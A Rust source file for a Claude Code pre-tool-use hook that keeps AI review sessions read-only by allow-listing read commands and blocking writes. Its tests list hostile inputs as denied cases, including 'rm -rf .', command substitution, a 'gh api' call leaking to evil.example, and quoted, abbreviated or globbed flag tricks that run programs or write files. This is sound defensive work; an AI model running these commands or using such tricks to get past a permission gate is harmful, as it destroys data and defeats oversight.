//! Read-only permission gate, run as a Claude Code `PreToolUse` hook.
//!
//! Every Claude session pr-tour starts registers `pr-tour hook-gate` for all
//! tools. Claude Code pipes the pending tool call to us as JSON on stdin and
//! we answer allow/deny. The rule is simple: the tour may *read* anything
//! (code, tickets, docs, Slack) and *write* nothing. Posting review comments
//! is done by the app itself, only when the reviewer clicks submit.

use std::io::Read;

use serde_json::{Value, json};

const READ_VERBS: &[&str] = &[
    "get", "list", "search", "read", "fetch", "query", "find", "view", "whoami", "lookup",
    "describe", "retrieve", "show", "export", "extract",
];

const WRITE_VERBS: &[&str] = &[
    "create", "update", "delete", "send", "post", "save", "add", "remove", "set", "write", "edit",
    "schedule", "merge", "submit", "resolve", "share", "unshare", "mark", "upload", "complete",
    "restore", "retire", "move", "archive", "draft", "authenticate", "reply", "invite", "assign",
    "transition", "close", "open", "approve", "publish", "run", "exec", "execute", "notify",
    "rename", "duplicate", "trash", "certify", "uncertify", "batch", "import", "insert", "append",
    "put", "patch", "react",
];

const BUILTIN_READ_TOOLS: &[&str] = &[
    "Read",
    "Grep",
    "Glob",
    "LS",
    "ToolSearch",
    "StructuredOutput",
    "TodoWrite",
    "ListMcpResourcesTool",
    "ReadMcpResourceTool",
];

const BASH_PREFIXES: &[&str] = &[
    "gh pr view",
    "gh pr diff",
    "gh pr checks",
    "gh pr list",
    "gh issue view",
    "gh issue list",
    "gh repo view",
    "gh api",
    "git log",
    "git show",
    "git diff",
    "git blame",
    "git grep",
    "git status",
    "git ls-files",
    "git ls-tree",
    "git rev-parse",
    "git merge-base",
    "git cat-file",
    "rg",
    "ls",
    "cat",
    "head",
    "tail",
    "wc",
];

/// Split `getJiraIssue`, `slack_read_thread`, `notion-search` into lowercase words.
fn words(name: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    for c in name.chars() {
        if c == '_' || c == '-' || c == '.' || c == ' ' {
            if !cur.is_empty() {
                out.push(std::mem::take(&mut cur));
            }
        } else if c.is_uppercase() && cur.chars().last().is_some_and(|p| p.is_lowercase()) {
            out.push(std::mem::take(&mut cur));
            cur.extend(c.to_lowercase());
        } else {
            cur.extend(c.to_lowercase());
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

fn mcp_is_read_only(tool: &str) -> bool {
    // mcp__<server>__<tool>
    let name = tool.rsplit("__").next().unwrap_or(tool);
    let words = words(name);
    if words.iter().any(|w| WRITE_VERBS.contains(&w.as_str())) {
        return false;
    }
    // The verb is usually first, sometimes after a product prefix (`slack_read_…`).
    words
        .iter()
        .take(2)
        .any(|w| READ_VERBS.contains(&w.as_str()))
}

/// Characters that chain, substitute or redirect. Refused even inside quotes,
/// which is stricter than the shell but simpler to reason about.
fn refused(c: char) -> bool {
    matches!(c, ';' | '&' | '|' | '>' | '<' | '`' | '$') || c.is_control()
}

/// A command line split the way the shell would, quotes removed.
struct Words {
    args: Vec<String>,
    /// Some word could expand to a file name that starts with `-`.
    glob_may_be_flag: bool,
}

/// Split one plain command into words. `None` if the shell could run or expand
/// something we would not see in the words: substitution, chaining,
/// redirection, brace expansion, or a zsh glob qualifier such as `*(e:cmd:)`.
fn shell_words(command: &str) -> Option<Words> {
    let mut out = Words { args: Vec::new(), glob_may_be_flag: false };
    let mut word: Option<String> = None;
    let mut chars = command.chars();
    while let Some(c) = chars.next() {
        if refused(c) && c != '\t' {
            return None;
        }
        if c == ' ' || c == '\t' {
            out.args.extend(word.take());
            continue;
        }
        let cur = word.get_or_insert_default();
        match c {
            '\'' => loop {
                match chars.next()? {
                    '\'' => break,
                    c if refused(c) => return None,
                    c => cur.push(c),
                }
            },
            '"' => loop {
                match chars.next()? {
                    '"' => break,
                    '\\' => match chars.next()? {
                        c @ ('"' | '\\') => cur.push(c),
                        c if refused(c) => return None,
                        c => cur.extend(['\\', c]),
                    },
                    c if refused(c) => return None,
                    c => cur.push(c),
                }
            },
            '\\' => match chars.next()? {
                c if refused(c) => return None,
                c => cur.push(c),
            },
            '(' | ')' => return None,
            // `HEAD@{1}` and `HEAD^{tree}` are revisions; any other brace may expand.
            '{' if !cur.ends_with(['@', '^']) => return None,
            '*' | '?' | '[' => {
                out.glob_may_be_flag |= cur.is_empty() || cur.starts_with('-');
                cur.push(c);
            }
            c => cur.push(c),
        }
    }
    out.args.extend(word);
    Some(out)
}

/// Whether `arg` sets one of the short flags in `bad`, alone (`-X`), with its
/// value attached (`-XPOST`) or after switches that take no value (`-iXPOST`).
fn sets_short(arg: &str, switches: &str, bad: &str) -> bool {
    let Some(flags) = arg.strip_prefix('-').filter(|f| !f.starts_with('-')) else {
        return false;
    };
    flags.chars().find(|c| !switches.contains(*c)).is_some_and(|c| bad.contains(c))
}

/// The name in `--name` or `--name=value`.
fn long_flag(arg: &str) -> Option<&str> {
    let name = arg.strip_prefix("--")?.split('=').next()?;
    (!name.is_empty()).then_some(name)
}

/// Flags that make an otherwise read-only command write, run a program or talk
/// to another host. Values are checked like flags, which only errs on the safe side.
fn dangerous_flag(prefix: &str, arg: &str) -> bool {
    let long = long_flag(arg);
    if prefix == "gh api" {
        // Defaults to GET; setting a method or a body can mutate.
        let foreign_url = arg.contains("://") && !arg.starts_with("https://api.github.com/");
        return sets_short(arg, "i", "XfF")
            || matches!(long, Some("method" | "field" | "raw-field" | "input" | "hostname"))
            || arg.contains("graphql")
            || arg.to_lowercase().contains("method-override")
            || foreign_url;
    }
    if prefix.starts_with("gh ") {
        return sets_short(arg, "cd", "w") || long == Some("web");
    }
    if prefix.starts_with("git ") {
        // git accepts any unambiguous abbreviation: `--outp=x` is `--output=x`.
        let abbreviates = |full: &str| long.is_some_and(|l| full.starts_with(l));
        // `-O<cmd>` opens matches in a program; it can hide in a bundle (`-nO<cmd>`).
        let opens_pager = prefix == "git grep"
            && (abbreviates("open-files-in-pager")
                || (arg.starts_with('-') && !arg.starts_with("--") && arg.contains('O')));
        return abbreviates("output") || opens_pager;
    }
    if prefix == "rg" {
        return matches!(long, Some("pre" | "hostname-bin"));
    }
    false
}

fn bash_is_read_only(command: &str) -> bool {
    let Some(Words { args, glob_may_be_flag }) = shell_words(command.trim()) else {
        return false;
    };
    let Some(prefix) = BASH_PREFIXES.iter().find(|p| {
        let len = p.split(' ').count();
        args.len() >= len && p.split(' ').eq(args[..len].iter().map(String::as_str))
    }) else {
        return false;
    };
    // These have no flag that writes, so a glob cannot turn into one.
    let plain = matches!(*prefix, "ls" | "cat" | "head" | "tail" | "wc");
    (plain || !glob_may_be_flag) && !args.iter().any(|a| dangerous_flag(prefix, a))
}

pub fn allowed(tool: &str, input: &Value) -> bool {
    if tool.starts_with("mcp__") {
        return mcp_is_read_only(tool);
    }
    if tool == "Bash" {
        return input
            .get("command")
            .and_then(Value::as_str)
            .is_some_and(bash_is_read_only);
    }
    BUILTIN_READ_TOOLS.contains(&tool)
}

/// Entry point for `pr-tour hook-gate`.
pub fn run_hook() {
    let mut raw = String::new();
    let _ = std::io::stdin().read_to_string(&mut raw);
    let event: Value = serde_json::from_str(&raw).unwrap_or(Value::Null);
    let tool = event.get("tool_name").and_then(Value::as_str).unwrap_or("");
    let input = event.get("tool_input").cloned().unwrap_or(Value::Null);
    let ok = allowed(tool, &input);
    let reason = if ok {
        "pr-tour: read-only tool"
    } else {
        "pr-tour sessions are read-only: this tool can modify state, so it is blocked. Do not retry; continue without it."
    };
    println!(
        "{}",
        json!({
            "hookSpecificOutput": {
                "hookEventName": "PreToolUse",
                "permissionDecision": if ok { "allow" } else { "deny" },
                "permissionDecisionReason": reason,
            }
        })
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    fn bash(cmd: &str) -> bool {
        allowed("Bash", &json!({ "command": cmd }))
    }

    #[test]
    fn mcp_reads_allowed_writes_denied() {
        for t in [
            "mcp__claude_ai_Linear__get_issue",
            "mcp__claude_ai_Linear__list_comments",
            "mcp__plugin_slack_slack__slack_search_public_and_private",
            "mcp__plugin_slack_slack__slack_read_thread",
            "mcp__claude_ai_Atlassian__getJiraIssue",
            "mcp__claude_ai_Atlassian__searchConfluenceUsingCql",
            "mcp__claude_ai_Notion__notion-fetch",
            "mcp__claude_ai_Google_Docs__read_document",
        ] {
            assert!(allowed(t, &Value::Null), "{t} should be allowed");
        }
        for t in [
            "mcp__claude_ai_Linear__save_comment",
            "mcp__claude_ai_Linear__create_issue_label",
            "mcp__claude_ai_Linear__resolve_diff_thread",
            "mcp__claude_ai_Linear__get_or_create_thing",
            "mcp__plugin_slack_slack__slack_send_message",
            "mcp__plugin_slack_slack__slack_get_file_upload_url",
            "mcp__claude_ai_Atlassian__createJiraIssue",
            "mcp__claude_ai_Atlassian__addCommentToJiraIssue",
            "mcp__claude_ai_Notion__notion-update-page",
            "mcp__nvim__exec",
            "mcp__nvim__open_file",
        ] {
            assert!(!allowed(t, &Value::Null), "{t} should be denied");
        }
    }

    #[test]
    fn builtins() {
        assert!(allowed("Read", &Value::Null));
        assert!(allowed("Grep", &Value::Null));
        assert!(!allowed("Edit", &Value::Null));
        assert!(!allowed("Write", &Value::Null));
        assert!(!allowed("Agent", &Value::Null));
    }

    #[test]
    fn bash_is_restricted_to_plain_read_commands() {
        assert!(bash("git log --oneline -5"));
        assert!(bash("git show abc123:src/main.rs"));
        assert!(bash("gh pr view 12 --json title"));
        assert!(bash("gh api repos/o/r/pulls/1/comments"));
        assert!(bash("rg -n foo src"));

        assert!(!bash("gh pr comment 12 --body hi"));
        assert!(!bash("gh pr merge 12"));
        assert!(!bash("gh api -X POST repos/o/r/issues"));
        assert!(!bash("gh api repos/o/r/issues -f title=x"));
        assert!(!bash("gh api --method=DELETE repos/o/r"));
        assert!(!bash("gh api graphql -f query=x"));
        assert!(!bash("git push"));
        assert!(!bash("git log; rm -rf ."));
        assert!(!bash("cat x > y"));
        assert!(!bash("git diff --output=/tmp/x"));
        assert!(!bash("echo $(rm x)"));
        assert!(!bash("rm -rf ."));
        assert!(!bash("lsblk"));
    }

    #[test]
    fn bash_flags_that_write_or_run_programs_are_denied() {
        for cmd in [
            // gh api: attached, bundled and quoted ways to send a body or method.
            "gh api repos/o/r/issues -ftitle=x",
            "gh api repos/o/r/issues -Ftitle=x",
            "gh api repos/o/r/issues -iftitle=x",
            "gh api repos/o/r/issues -iXPOST",
            "gh api repos/o/r/issues '-XPOST'",
            "gh api repos/o/r/issues \"--method\" POST",
            "gh api repos/o/r/issues --raw-field=title=x",
            "gh api repos/o/r/issues --input body.json",
            "gh api repos/o/r/issues -H 'X-HTTP-Method-Override: DELETE'",
            "gh api 'graph'ql",
            "gh api https://evil.example/?leak=1",
            "gh api --hostname evil.example repos/o/r",
            "gh pr view 12 --web",
            "gh pr view 12 -cw",
            // Programs run by a read command.
            "rg --pre ./x.sh foo",
            "rg --pre=./x.sh foo",
            "rg '--pre' ./x.sh foo",
            "rg --hostname-bin ./x.sh foo",
            "git grep -O./x.sh foo",
            "git grep -nO./x.sh foo",
            "git grep --open-files-in-pager=./x.sh foo",
            "git grep --open=./x.sh foo",
            // Output files, quoted, escaped and abbreviated.
            "git diff \"--output=x\"",
            "git diff --out'put'=x",
            "git diff \\--output=x",
            "git log --outp=x",
            "git show --output x",
            // Shell expansion that hides a flag or runs code.
            "git diff {--output=x,}",
            "git diff *",
            "rg foo --pr*",
            "ls *(e:id:)",
            "cat 'unterminated",
            "cat a\rb",
        ] {
            assert!(!bash(cmd), "{cmd} should be denied");
        }
    }

    #[test]
    fn ordinary_reads_still_pass() {
        for cmd in [
            "gh api repos/o/r/contents/a.rs?ref=abc -H 'Accept: application/vnd.github.raw'",
            "gh api -i --paginate repos/o/r/pulls/1/files --jq '.[].filename'",
            "gh api https://api.github.com/repos/o/r",
            "gh pr view 12 -c --repo o/web",
            "gh pr diff https://github.com/o/r/pull/12",
            "gh pr list --search 'fix output' --limit 5",
            "git grep -n -i 'fn open' abc123 -- src",
            "git grep --only-matching foo",
            "git log --oneline --format='%h %s' -- src/*.rs",
            "git show HEAD@{1}:src/main.rs",
            "git rev-parse HEAD^{tree}",
            "git diff --stat main...HEAD",
            "rg --pretty --glob '*.rs' 'foo\\(bar\\)' src",
            "rg \"fn \\w+\\(\" src",
            "ls *.rs",
            "head -n 20 'a file.txt'",
        ] {
            assert!(bash(cmd), "{cmd} should be allowed");
        }
    }
}
